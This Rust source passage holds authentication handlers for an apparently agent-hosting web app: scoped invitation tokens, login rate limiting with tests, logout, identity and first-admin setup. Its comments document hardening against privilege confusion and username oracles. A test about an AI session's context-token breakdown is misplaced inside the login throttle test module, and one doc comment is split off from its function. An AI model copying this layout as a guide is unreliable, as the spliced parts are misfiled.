pub struct MintReferenceTokenRequest {
    #[serde(default)]
    pub name: String,
    /// `viewer`, `operator` or `admin` - parsed, never trusted.
    #[serde(default)]
    pub grants_role: String,
    /// Empty = every server, exactly like `accounts.server_scope`.
    #[serde(default)]
    pub server_scope: Vec<String>,
    /// A finite number of uses. Zero or negative reads as one.
    #[serde(default)]
    pub uses_total: i64,
    #[serde(default)]
    pub expires_at: Option<String>,
}

#[derive(Deserialize)]
pub struct RedeemReferenceTokenRequest {
    pub token: String,
}

/// The role a principal may hand out, and the servers it may cover.
///
/// A minted invitation is narrower than the account that minted it, or the whole
/// feature is theatre: an operator who could invite an admin has simply found a
/// second way to become one.
fn minter_authority(p: &crate::accounts::Principal) -> (crate::accounts::AccountRole, Vec<String>) {
    match p {
        crate::accounts::Principal::Account { role, server_scope, .. }
        | crate::accounts::Principal::ApiKey { role, server_scope, .. } => (*role, server_scope.clone()),
        // The legacy bearer is pinned to Operator and single-user local mode is
        // the operator at their own machine, so the honest ceilings are those.
        crate::accounts::Principal::StaticToken => (crate::accounts::AccountRole::Operator, Vec::new()),
        crate::accounts::Principal::LocalTrusted => (crate::accounts::AccountRole::Admin, Vec::new()),
        // Unreachable from the mint handler, which now refuses anything that does not
        // resolve. Kept as the closed-door default: an unrecognised caller maps
        // to the LOWEST privilege, never the highest, so a future caller that
        // forgets to refuse it still cannot mint more than a viewer.
        crate::accounts::Principal::Anonymous => (crate::accounts::AccountRole::Viewer, Vec::new()),
    }
}

/// `POST /api/auth/reference-tokens` - mint a scoped invitation.
///
/// The cap is the whole point, and it is explicit rather than derived: the
/// granted role must be one the minter may grant (`AccountRole::may_grant`), and
/// the token's server scope must be WITHIN the minter's own. A token scoped
/// broader than the account that minted it is an invitation the minter itself
/// could not use, which is how a narrow invitation ends up granting more than
/// its issuer.
pub async fn mint_reference_token(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(request): Json<MintReferenceTokenRequest>,
) -> Result<Json<serde_json::Value>, ApiError> {
    // Who is asking - resolved through BOTH credential shapes, not just sessions.
    //
    // This used `current_principal`, which resolves a SESSION ONLY and collapses
    // anything else to `Anonymous`. With the mint route now at `View`, an API key
    // passes the middleware (a key's principal satisfies `View` when its scope
    // holds `view`) and then reaches this handler AS `Anonymous` - which
    // `minter_authority` maps to `Viewer`, so a viewer-invites-a-viewer mint sails
    // through both caps and the key guard never sees an `ApiKey` variant at all.
    // That is privilege confusion: the middleware believes it is talking to an
    // operator's read-only key while the handler believes it is talking to
    // nobody. Resolve the credential the same way the middleware did, and refuse
    // outright anything that does not resolve.
    //
    // No accounts at all is single-user local mode, where the caller at the
    // machine is the operator: that keeps its `LocalTrusted` ceiling.
    let principal = if account_count(&state) == 0 {
        crate::accounts::Principal::LocalTrusted
    } else {
        match resolve_any_credential(&state, &headers, attached.as_ref().map(|e| &e.0)) {
            Some(p) => p,
            None => {
                return Err(ApiError::from((StatusCode::UNAUTHORIZED,
                    "Sign in to issue an invitation.".to_string())))
            }
        }
    };
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((
            StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string(),
        )));
    };
    let requested_role = crate::accounts::AccountRole::parse(&request.grants_role)
        .unwrap_or(crate::accounts::AccountRole::Viewer);
    let (minter_role, minter_scope) = minter_authority(&principal);

    // CAP ONE: the role. Never the derived `Ord` - see `AccountRole::may_grant`.
    if !minter_role.may_grant(requested_role) {
        return Err(ApiError::from((StatusCode::FORBIDDEN,
            "You cannot issue an invitation granting that role.".to_string())));
    }
    // CAP TWO: the servers. A blank id in the request is refused by
    // `scope_allows` rather than silently matching everything.
    let requested_scope: Vec<String> = request
        .server_scope
        .iter()
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
        .collect();
    if request.server_scope.len() != requested_scope.len()
        || !crate::accounts::scope_within(&minter_scope, &requested_scope)
    {
        return Err(ApiError::from((StatusCode::FORBIDDEN,
            "An invitation cannot cover servers the issuer cannot reach.".to_string())));
    }

    // A scoped API KEY may not mint a standing invitation.
    //
    // This gate used to be `ManageAccounts`, which made the whole feature admin-
    // only and left `may_grant` as dead code: only an Admin holds that
    // capability, and an admin may grant any role, so the cap could never fire
    // for anyone it was written to bound. The route is now at `View` so an
    // operator can reach it, and `may_grant` is the actual gate - see the
    // comment on the route in `route_capability`.
    //
    // A key is refused outright rather than bounded, and deliberately: a key is
    // ALREADY a bounded delegation of one account's authority, and letting it
    // issue a second, different delegation turns a revocable leaf into a branch.
    // Revoking the key would not withdraw an invitation it had already handed
    // out.
    if principal.is_api_key() {
        return Err(ApiError::from((StatusCode::FORBIDDEN,
            "A scoped API key cannot issue an invitation.".to_string())));
    }

    let (rec, plaintext) = db
        .mint_reference_token(
            &request.name,
            requested_role,
            requested_scope,
            request.uses_total,
            request.expires_at,
        )
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "reference_token_minted",
        &rec.id,
        &format!(
            "{} invited as {} for {} use(s)",
            principal.label(),
            requested_role.as_str(),
            rec.uses_total
        ),
    );
    Ok(Json(serde_json::json!({
        // Shown ONCE, here. It is stored only as a digest.
        "token": plaintext,
        "invitation": rec.to_public(),
    })))
}

/// `GET /api/auth/reference-tokens` - every invitation, digests never included.
pub async fn list_reference_tokens(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let principal = current_principal(&state, &headers, attached.as_ref().map(|e| &e.0));
    if !principal.can(crate::accounts::Capability::ManageAccounts) {
        return Err(ApiError::from((
            StatusCode::FORBIDDEN,
            "Your access level does not allow this action (manage_accounts required).".to_string(),
        )));
    }
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((
            StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string(),
        )));
    };
    let tokens = db
        .list_reference_tokens()
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    // `to_public` is the only shape that leaves here: the digest column is read
    // by the database layer and deliberately dropped before the response.
    let public: Vec<crate::db::ReferenceTokenPublic> =
        tokens.iter().map(|t| t.to_public()).collect();
    Ok(Json(serde_json::json!({ "tokens": public })))
}

/// `POST /api/auth/reference-tokens/:id/revoke`.
pub async fn revoke_reference_token(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Path(id): Path<String>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let principal = current_principal(&state, &headers, attached.as_ref().map(|e| &e.0));
    if !principal.can(crate::accounts::Capability::ManageAccounts) {
        return Err(ApiError::from((
            StatusCode::FORBIDDEN,
            "Your access level does not allow this action (manage_accounts required).".to_string(),
        )));
    }
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((
            StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string(),
        )));
    };
    let revoked = db
        .revoke_reference_token(&id)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    audit(
        &state,
        &audit_actor(&state, &headers),
        "reference_token_revoked",
        &id,
        if revoked { "revoked" } else { "already dead" },
    );
    Ok(Json(serde_json::json!({ "revoked": revoked })))
}

/// `POST /api/auth/reference` - redeem an invitation.
///
/// Throttled GLOBALLY on a fixed key, not on a caller-chosen one: an attacker
/// spraying distinct tokens would otherwise get a fresh budget per token, so the
/// throttle would measure nothing. The plaintext is the caller's own business,
/// so this is NOT gated on the peer address - unlike the owner code, which is
/// minted on the machine and only ever shown over loopback.
///
/// Every refusal answers with the same opaque message and the same status: telling
/// 'used up' from 'revoked' from 'never existed' tells an attacker which tokens
/// are real.
pub async fn redeem_reference_token(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    Json(payload): Json<RedeemReferenceTokenRequest>,
) -> Result<Response, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((
            StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string(),
        )));
    };
    let wait = reference_throttle::check(REFERENCE_THROTTLE_KEY);
    if wait > 0 {
        return Err(ApiError::from((
            StatusCode::TOO_MANY_REQUESTS,
            format!("Too many failed attempts. Try again in {} seconds.", wait),
        )));
    }
    let _ = db.prune_expired_sessions();

    let redeemed = match db.redeem_reference_token(&payload.token) {
        Ok(r) => {
            reference_throttle::record_success(REFERENCE_THROTTLE_KEY);
            r
        }
        // One message for all four dead kinds, on purpose.
        Err(reason) => {
            reference_throttle::record_failure(REFERENCE_THROTTLE_KEY);
            return Err(ApiError::from((
                StatusCode::UNAUTHORIZED,
                reason.message().to_string(),
            )));
        }
    };

    // The session is minted exactly the way `auth_setup` and `auth_owner` mint
    // one: a fresh raw token, its digest stored, the standard TTL, and the same
    // cookie so the next page load is already signed in.
    let token = crate::accounts::generate_session_token();
    let digest = crate::accounts::session_token_digest(&token);
    db.create_session(&redeemed.account.id, &digest, crate::accounts::SESSION_TTL_SECS)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let _ = db.touch_account_login(&redeemed.account.id);
    audit(
        &state,
        &audit_actor(&state, &headers),
        "reference_token_redeemed",
        &redeemed.account.username,
        &format!(
            "invitation {} granted {}",
            redeemed.token_name,
            redeemed.grants_role.as_str()
        ),
    );

    let body = serde_json::json!({
        "token": token,
        "account": account_json(&redeemed.account),
        "expires_in_secs": crate::accounts::SESSION_TTL_SECS,
        // Which invitation was spent - the caller knew its name already, and the
        // digest is never part of any response.
        "invitation": redeemed.token_name,
        "grants_role": redeemed.grants_role.as_str(),
    });

    let mut resp = Json(body).into_response();
    let cookie = format!(
        "harness_session={}; HttpOnly; SameSite=Strict; Path=/; Max-Age={}",
        token,
        crate::accounts::SESSION_TTL_SECS
    );
    if let Ok(value) = axum::http::HeaderValue::from_str(&cookie) {
        resp.headers_mut().insert(axum::http::header::SET_COOKIE, value);
    }
    Ok(resp)
}

/// `POST /api/auth/login` - exchange a username and password for a session token.
///
/// The token is returned once and never stored in the clear anywhere, so a
/// caller that loses it must log in again rather than ask for it back.
///
/// The failure message is deliberately the same for "no such user", "wrong
/// password" and "account disabled": telling them apart turns this endpoint into
/// a username oracle.
/// Failed-login bookkeeping, and the limits that make it matter.
///
/// The account system exists to enforce access levels, so its own door has to be
/// harder to push than the rest of the app is. Without this the login endpoint is
/// an unlimited password oracle: the UI's own boot fires a couple of requests per
/// open, and anything that can reach the port can try passwords as fast as the
/// network allows. A lockout here is not security theatre - a 10-character
/// password has real entropy, but only against an attacker who has to actually
/// spend the time to try.
///
/// In-memory on purpose. A lockout that survives a restart would let anyone who
/// can restart the process clear it, and a DB migration to store a counter is a
/// lot of surface for a value that is only meaningful within one boot. The map is
/// bounded, so a flood of distinct usernames cannot grow it without limit.
mod login_throttle {
    use std::collections::HashMap;
    use std::sync::Mutex;
    use std::time::{Duration, Instant};

    /// Failed attempts allowed inside the window before the lockout engages.
    pub const MAX_FAILURES: u32 = 10;
    /// How long the failure count is remembered.
    pub const WINDOW: Duration = Duration::from_secs(15 * 60);
    /// How long a locked-out username is refused, from the last failure.
    pub const LOCKOUT: Duration = Duration::from_secs(15 * 60);
    /// Hard cap on remembered usernames; the oldest entry is dropped first.
    const MAX_ENTRIES: usize = 4096;

    #[derive(Default)]
    struct State {
        /// username -> (failures in this sequence, first failure, last failure)
        ///
        /// First and last are tracked SEPARATELY, and that separation is the
        /// whole fix. The first version stored only the last failure and
        /// compared against it to decide whether the window had passed - but it
        /// overwrote that timestamp on every failure, so the elapsed time was
        /// always zero and the window branch was unreachable. The counter
        /// therefore never decayed: nine failures spread over a year would still
        /// lock the account on the tenth, which is both an accidental lockout of
        /// a legitimate user and a free way to arm one.
        entries: HashMap<String, (u32, Instant, Instant)>,
    }

    static STATE: std::sync::OnceLock<Mutex<State>> = std::sync::OnceLock::new();

    fn state() -> &'static Mutex<State> {
        STATE.get_or_init(|| Mutex::new(State::default()))
    }

    /// Seconds the caller must wait, or 0 if a login attempt is allowed.
    pub fn check(username: &str) -> u64 {
        let key = username.trim().to_ascii_lowercase();
        let Ok(guard) = state().lock() else { return 0 };
        let Some((fails, _first, last)) = guard.entries.get(&key) else {
            return 0;
        };
        // The lockout runs from the LAST failure, so a quiet period clears it
        // even if the failure count is never reset.
        if *fails < MAX_FAILURES || last.elapsed() > LOCKOUT {
            return 0;
        }
        (LOCKOUT - last.elapsed()).as_secs()
    }

    /// Record a failure. Returns true if this attempt is what engages the lockout.
    pub fn record_failure(username: &str) -> bool {
        let key = username.trim().to_ascii_lowercase();
        let Ok(mut guard) = state().lock() else { return false };
        let now = Instant::now();
        let entry = guard
            .entries
            .entry(key)
            .or_insert((0, now, now));
        // THE WINDOW, MEASURED FROM THE FIRST FAILURE OF THIS SEQUENCE. If the
        // spread-out attempts exceed the window, this is a fresh sequence and the
        // count starts again - which is what makes nine failures over a year
        // harmless instead of a loaded lockout.
        if now.duration_since(entry.1) > WINDOW {
            *entry = (1, now, now);
            return false;
        }
        entry.0 += 1;
        entry.2 = now;
        if entry.0 >= MAX_FAILURES {
            return true;
        }
        // Bounded memory: a flood of distinct usernames must not grow the map
        // without limit. Drop the oldest remembered entry.
        if guard.entries.len() > MAX_ENTRIES {
            if let Some(oldest) = guard
                .entries
                .iter()
                .min_by_key(|(_, (_, _, last))| *last)
                .map(|(k, _)| k.clone())
            {
                guard.entries.remove(&oldest);
            }
        }
        false
    }

    /// Clear the counter after a successful login.
    pub fn record_success(username: &str) {
        let key = username.trim().to_ascii_lowercase();
        let Ok(mut guard) = state().lock() else { return };
        guard.entries.remove(&key);
    }

    #[cfg(test)]
    mod tests {
        use super::*;

        #[test]
        fn failures_accumulate_into_a_lockout() {
            let user = "throttle-a";
            for _ in 0..(MAX_FAILURES - 1) {
                record_failure(user);
            }
            assert_eq!(check(user), 0, "below the threshold a login must still be allowed");
            record_failure(user);
            assert!(check(user) > 0, "reaching the threshold must lock the account out");
        }

        #[test]
        fn a_success_clears_the_counter() {
            let user = "throttle-b";
            for _ in 0..(MAX_FAILURES - 1) {
                record_failure(user);
            }
            record_success(user);
            assert_eq!(check(user), 0);
            record_failure(user);
            assert_eq!(check(user), 0, "a cleared counter must start from one, not resume");
        }

        #[test]
        fn case_and_whitespace_are_the_same_account() {
            record_success("throttle-c");
            record_failure("  ThRotTlE-C  ");
            record_failure("throttle-c");
            let same = check("THROTTLE-C");
            record_success("throttle-c");
            assert_eq!(same, 0, "two failures are not a lockout, but they must be counted together");
        }

        /// THE BUG THIS PINS: the failure sequence must EXPIRE.
        ///
        /// The first version stored only the timestamp of the last failure and
        /// compared the current time against it - while overwriting that
        /// timestamp on every failure. The elapsed time was therefore always
        /// zero, the window branch was unreachable, and the counter never decayed:
        /// nine failures spread over a year would still lock the account on the
        /// tenth. That is an accidental lockout of a legitimate user and a free
        /// way to arm one.
        #[test]
        fn a_stale_sequence_starts_over() {
            let user = "throttle-d";
            for _ in 0..(MAX_FAILURES - 1) {
                record_failure(user);
            }
            assert_eq!(check(user), 0, "still under the threshold");
            // Age the sequence past the window. The real code does this by the
            // passage of time; the test does it directly so it does not have to
            // sleep for fifteen minutes.
            {
                let mut guard = state().lock().unwrap();
                if let Some(entry) = guard.entries.get_mut(user) {
                    entry.1 = Instant::now() - (WINDOW + Duration::from_secs(1));
                }
            }
            // One more failure must be a FRESH sequence, not the tenth.
            record_failure(user);
            assert_eq!(
                check(user),
                0,
                "a failure sequence older than the window must start over, not lock out"
            );
            for _ in 0..(MAX_FAILURES - 2) {
                record_failure(user);
            }
            assert_eq!(check(user), 0, "a fresh sequence needs its own full count");
            record_failure(user);
            assert!(check(user) > 0, "a full fresh sequence must still be able to lock out");
        }

        #[test]
        fn the_lockout_expires_from_the_last_failure_not_the_first() {
            let user = "throttle-e";
            for _ in 0..MAX_FAILURES {
                record_failure(user);
            }
            assert!(check(user) > 0, "a full sequence locks out");
            {
                let mut guard = state().lock().unwrap();
                if let Some(entry) = guard.entries.get_mut(user) {
                    entry.2 = Instant::now() - (LOCKOUT + Duration::from_secs(1));
                }
            }
            assert_eq!(
                check(user),
                0,
                "a quiet period past the lockout must clear it even though the count never reset"
            );
        }
    /// The context breakdown must attribute each role, split skills out of the
    /// system prompt, count the tool schemas the meter counts, and label itself
    /// an estimate.
    ///
    /// The web console's ring shows a total; the click behind it needs "what took
    /// the space". This pins the attribution: a system message carrying an
    /// injected-instruction marker counts as skills, not base prompt, every
    /// message lands in a bucket that exists, and the total is the METER's
    /// number - the same context estimate plus the same registry schema estimate
    /// the runner sends in `TokenUsageUpdate`. The two used to disagree (2,056 in
    /// the popover against 7.7k on the ring) because the schema tokens were in
    /// neither the rows nor the total.
    #[tokio::test]
    async fn a_context_breakdown_attributes_each_role_and_label_itself_an_estimate() {
        use crate::engine::context::{ChatMessage, ConversationContext};
        let state = crate::state::AppState::new(crate::config::HarnessConfig::default());
        let sid = "ses-ctx-test".to_string();
        state
            .create_session_with_options(
                sid.clone(),
                "context".into(),
                "harness".into(),
                None,
                None,
                None,
                "idle",
            )
            .await;
        let messages = vec![
            // The base prompt: long, and NOT carrying a skill marker.
            ChatMessage::system("You are the Harness agent. ".repeat(400)),
            // An injected instruction: must be counted as skills.
            ChatMessage::system("Skill /compaction applies here. ".repeat(40)),
            ChatMessage::user("audit the prefix"),
            ChatMessage::assistant(Some("reading files".into()), None, None),
            ChatMessage {
                role: "tool".into(),
                content: Some("file contents".into()),
                reasoning_content: None,
                tool_call_id: Some("c1".into()),
                tool_calls: None,
                attachments: Vec::new(),
            },
        ];
        {
            let mut lock = state.sessions.write().await;
            if let Some(s) = lock.get_mut(&sid) {
                s.llm_messages = messages.clone();
            }
        }

        // The meter's own number, computed from the same two functions the
        // runner uses: the conversation estimate plus the schema estimate.
        let meter_schema = state
            .get_registry_snapshot()
            .await
            .get_tools_schema_for_mode_cached(true, false)
            .1;
        assert!(meter_schema > 0, "a default registry has a tool surface to count");
        let meter_total =
            ConversationContext::from_messages(messages, 16 * 1024).estimate_tokens() + meter_schema;

        // Two usage samples for the session, the way the event sink records
        // them: `prompt_tokens` is cumulative within a run, so the second
        // call's prompt is the delta (1,700 - 1,000) and that is what the
        // breakdown must serve as the provider's last count.
        {
            let mut ledger =
                super::super::cost_ledger().lock().unwrap_or_else(|e| e.into_inner());
            let rollup = ledger.sessions.entry(sid.clone()).or_default();
            rollup.fold_token_usage(1_000, 100, 0, 5_000, 262_144);
            rollup.fold_token_usage(1_700, 200, 0, 5_600, 262_144);
        }

        let res = super::super::get_session_context(
            axum::extract::State(state),
            axum::extract::Path(sid.clone()),
        )
        .await;
        let body = res.expect("the endpoint answers").0;
        // It says plainly that it is an estimate.
        assert_eq!(body["estimated"], serde_json::json!(true));
        assert!(
            body["method"].as_str().unwrap_or("").contains("not a tokeniser"),
            "the method note must say it is not a tokeniser"
        );
        // Six buckets, in a stable order: the five message buckets plus the
        // tool surface.
        let buckets = body["buckets"].as_array().unwrap();
        assert_eq!(buckets.len(), 6);
        let names: Vec<&str> = buckets.iter().map(|b| b["bucket"].as_str().unwrap()).collect();
        assert_eq!(
            names,
            vec!["system", "skills", "tool_schema", "user", "assistant", "tool"]
        );
        // The base prompt is attributed to system, the injected instruction to skills.
        let sys = buckets.iter().find(|b| b["bucket"] == "system").unwrap();
        let skl = buckets.iter().find(|b| b["bucket"] == "skills").unwrap();
        assert!(sys["tokens"].as_u64().unwrap() > 0, "the base prompt is attributed to system");
        assert!(skl["tokens"].as_u64().unwrap() > 0, "the injected instruction is attributed to skills");
        assert_eq!(sys["messages"].as_u64().unwrap(), 1);
        assert_eq!(skl["messages"].as_u64().unwrap(), 1);
        // Each other role is attributed too.
        for want in ["user", "assistant", "tool"] {
            let b = buckets.iter().find(|x| x["bucket"] == want).unwrap();
            assert_eq!(b["messages"].as_u64().unwrap(), 1, "{want} is attributed");
            assert!(b["tokens"].as_u64().unwrap() > 0, "{want} has tokens");
        }
        // The schema row is the meter's schema number, and the total is the
        // meter's total - not a hand sum that can drift from either.
        let schema = buckets.iter().find(|b| b["bucket"] == "tool_schema").unwrap();
        assert_eq!(schema["tokens"].as_u64().unwrap() as usize, meter_schema);
        assert_eq!(body["tools_schema_tokens"].as_u64().unwrap() as usize, meter_schema);
        assert_eq!(body["estimated_tokens"].as_u64().unwrap() as usize, meter_total);
        // The provider's own count rides beside the estimate, not in place of
        // it: the delta of the two recorded samples.
        assert_eq!(body["provider_prompt_tokens"], serde_json::json!(700));
        // The buckets account for the whole total, so the breakdown cannot claim
        // more or less than the total it explains.
        let sum: u64 = buckets.iter().map(|b| b["tokens"].as_u64().unwrap()).sum();
        assert_eq!(sum, body["estimated_tokens"].as_u64().unwrap());
        // An unknown session is an error, not zeroes.
        let missing = super::super::get_session_context(
            axum::extract::State(crate::state::AppState::new(crate::config::HarnessConfig::default())),
            axum::extract::Path("no-such".to_string()),
        )
        .await;
        assert!(missing.is_err(), "an unknown session must 404");
        // Leave the shared process ledger as it was found.
        super::super::cost_ledger()
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .sessions
            .remove(&sid);
    }

    }
}

pub async fn auth_login(
    State(state): State<AppState>,
    Json(payload): Json<LoginRequest>,
) -> Result<Response, ApiError> {
    const GENERIC: &str = "Incorrect username or password.";
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string())));
    };
    let _ = db.prune_expired_sessions();

    // The lockout is keyed on the username, and is checked BEFORE any password
    // work: an attacker who is locked out should not be able to spend the
    // server's Argon2 time on attempts that will be refused anyway.
    let username = payload.username.trim().to_string();
    let wait = login_throttle::check(&username);
    if wait > 0 {
        return Err(ApiError::from((
            StatusCode::TOO_MANY_REQUESTS,
            format!("Too many failed attempts. Try again in {} seconds.", wait),
        )));
    }

    let (account, stored_hash) = match db.find_account_by_username(&username) {
        Ok(Some(pair)) => pair,
        // A missing account and a wrong password are the same answer, and both
        // count toward the lockout so an unknown username cannot be swept.
        _ => {
            login_throttle::record_failure(&username);
            return Err(ApiError::from((StatusCode::UNAUTHORIZED, GENERIC.to_string())));
        }
    };
    if account.disabled {
        // The SAME 401 as every other failure, and a recorded failure too.
        //
        // This used to answer 403 with "This account has been disabled", which
        // made the endpoint an unlimited-rate username oracle: 401 = no such
        // account, 403 = it exists and is disabled. Worse, this branch was the
        // only one that did NOT call `record_failure`, so the sweep it enabled
        // was not even rate-limited - the exact defence the throttle exists for,
        // skipped by one branch (round-24 red team P3-2).
        //
        // The cost of the fix is that a genuinely disabled user is told nothing
        // distinguishing. That is the right trade: the message tells them to
        // contact an administrator, which is what they must do anyway, and the
        // oracle is closed.
        login_throttle::record_failure(&username);
        return Err(ApiError::from((StatusCode::UNAUTHORIZED, GENERIC.to_string())));
    }
    if !crate::accounts::verify_password(&payload.password, &stored_hash) {
        login_throttle::record_failure(&username);
        return Err(ApiError::from((StatusCode::UNAUTHORIZED, GENERIC.to_string())));
    }
    login_throttle::record_success(&username);

    let token = crate::accounts::generate_session_token();
    let digest = crate::accounts::session_token_digest(&token);
    db.create_session(&account.id, &digest, crate::accounts::SESSION_TTL_SECS)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    let _ = db.touch_account_login(&account.id);

    let mut resp = Json(serde_json::json!({
        "token": token,
        "account": account_json(&account),
        "expires_in_secs": crate::accounts::SESSION_TTL_SECS,
    }))
    .into_response();

    // ALSO SET THE TOKEN AS A COOKIE, and that cookie is what carries the SSE
    // stream.
    //
    // `EventSource` cannot send an `Authorization` header, so the only way it can
    // authenticate at all is a query-string token - and a query string is a place
    // a credential must never live: it lands in proxy access logs, HAR exports,
    // bug-report screenshots and browser history (round-24 red team P3-1). The UI
    // used to append the session token, so every `GET /api/sessions/*/events`
    // line exposed a full 30-day role-bearing token.
    //
    // A cookie is the fix, because the browser attaches it to same-origin
    // requests automatically - including `EventSource`. `HttpOnly` also keeps it
    // out of reach of any script on the page, which `localStorage` does not, and
    // `SameSite=Strict` means it is never sent cross-origin, which the middleware
    // already refuses anyway.
    let cookie = format!(
        "harness_session={}; HttpOnly; SameSite=Strict; Path=/; Max-Age={}",
        token,
        crate::accounts::SESSION_TTL_SECS
    );
    if let Ok(value) = axum::http::HeaderValue::from_str(&cookie) {
        resp.headers_mut().insert(axum::http::header::SET_COOKIE, value);
    }
    Ok(resp)
}

/// `POST /api/auth/logout` - drop this token's session.
///
/// Always 200, whether or not the token was still valid: a caller logging out an
/// already-expired token should not be told it failed, and telling them it
/// "succeeded" would confirm the token had been live.
pub async fn auth_logout(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
) -> Response {
    if let (Some(db), Some(tok)) = (state.db.as_ref(), session_token_from_headers(&headers)) {
        let _ = db.delete_session_by_token(&tok);
    }
    let mut resp = Json(serde_json::json!({ "status": "signed_out" })).into_response();
    // Clear the cookie the login set. Without this, signing out removes the
    // server-side session but the browser keeps sending the dead token, and every
    // subsequent request looks like an unknown session rather than a clean
    // 401 - so the UI shows the login prompt with a stale token that can never
    // work again.
    let clear = "harness_session=; HttpOnly; SameSite=Strict; Path=/; Max-Age=0";
    if let Ok(value) = axum::http::HeaderValue::from_str(clear) {
        resp.headers_mut().insert(axum::http::header::SET_COOKIE, value);
    }
    resp
}

/// `GET /api/auth/me` - the caller's identity, access level and capabilities.
///
/// The UI needs this to decide what to render, and reading it from a cached
/// login response would go stale the moment an admin changes someone's role.
pub async fn auth_me(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
) -> Json<serde_json::Value> {
    let principal = current_principal(&state, &headers, attached.as_ref().map(|e| &e.0));
    let caps: Vec<&'static str> = crate::accounts::Capability::all()
        .iter()
        .filter(|c| principal.can(**c))
        .map(|c| c.as_str())
        .collect();
    Json(serde_json::json!({
        "principal": principal.label(),
        "is_account": principal.is_account(),
        "account_id": principal.account_id(),
        "username": match &principal {
            crate::accounts::Principal::Account { username, .. } => Some(username.clone()),
            _ => None,
        },
        "role": match &principal {
            crate::accounts::Principal::Account { role, .. } => Some(role.as_str()),
            _ => None,
        },
        "capabilities": caps,
        "accounts_exist": account_count(&state) > 0,
    }))
}

#[derive(Deserialize)]
pub struct SetupRequest {
    pub username: String,
    pub password: String,
    pub confirm: String,
}

/// `POST /api/auth/setup` - create the FIRST account, which becomes admin.
///
/// **Bootstrap and only bootstrap.** Once any account exists this refuses with
/// 409, because the one request that may run unauthenticated is the one that
/// could create an admin - and a setup endpoint that stayed open would let any
/// page on the machine mint itself an administrator forever.
pub async fn auth_setup(
    State(state): State<AppState>,
    Json(payload): Json<SetupRequest>,
) -> Result<Response, ApiError> {
    let Some(db) = state.db.as_ref() else {
        return Err(ApiError::from((StatusCode::SERVICE_UNAVAILABLE,
            "No account database on this installation.".to_string())));
    };
    if db.count_accounts().unwrap_or(0) > 0 {
        return Err(ApiError::from((StatusCode::CONFLICT,
            "This installation is already set up. Sign in as an administrator to add accounts."
                .to_string())));
    }
    let username = crate::accounts::validate_username(&payload.username)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;
    crate::accounts::validate_password(&payload.password)
        .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?;
    if payload.password != payload.confirm {
        return Err(ApiError::from((StatusCode::BAD_REQUEST,
            "The two passwords do not match.".to_string())));
    }
    let hash = crate::accounts::hash_password(&payload.password)
        .map_err(|e| ApiError::from((StatusCode::INTERNAL_SERVER_ERROR, e)))?;
    // The first account is an admin. That is not a convenience choice: there is
    // nobody else who could grant it, so a first account that was merely an
    // operator could never promote itself or anyone else.
    //
    // The count checked at the top of this function and this insert are one
    // decision, and two requests can both pass that check before either
    // inserts. Re-checking under the admin lock is what makes the second one
    // lose: the hash above is deliberately computed OUTSIDE it (Argon2 is the
    // expensive part and holds no shared state), while the decision and the
    // insert are serialized.
    let account = {
        let _guard = lock_admin_mutations();
        if db.count_accounts().unwrap_or(0) > 0 {
            return Err(ApiError::from((StatusCode::CONFLICT,
                "This installation is already set up. Sign in as an administrator to add accounts."
                    .to_string())));
        }
        db.create_account(&username, &hash, crate::accounts::AccountRole::Admin)
            .map_err(|e| ApiError::from((StatusCode::BAD_REQUEST, e)))?
    };

    // Sign them in immediately. Requiring a second form right after the first
    // is pure friction, and it invites the reasonable conclusion that the setup
    // did not work.
    let token = crate::accounts::generate_session_token();
    let digest = crate::accounts::session_token_digest(&token);
    let _ = db.create_session(&account.id, &digest, crate::accounts::SESSION_TTL_SECS);
    let _ = db.touch_account_login(&account.id);

    let mut resp = Json(serde_json::json!({
        "status": "created",
        "token": token,
        "account": account_json(&account),
        "expires_in_secs": crate::accounts::SESSION_TTL_SECS,
        "note": "You are the administrator. Keep this password somewhere safe - it cannot be recovered.",
    }))
    .into_response();
    // The same cookie the login sets, so the freshly-created administrator is
    // signed in with a credential that never has to appear in a URL.
    let cookie = format!(
        "harness_session={}; HttpOnly; SameSite=Strict; Path=/; Max-Age={}",
        token,
        crate::accounts::SESSION_TTL_SECS
    );
    if let Ok(value) = axum::http::HeaderValue::from_str(&cookie) {
        resp.headers_mut().insert(axum::http::header::SET_COOKIE, value);
    }
    Ok(resp)
}

/// `GET /api/auth/keys` - the signed-in account's API keys.
///
/// Every role may see its own keys; that is what makes a key revocable without
/// an administrator. Digests are never returned.
pub async fn list_api_keys(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
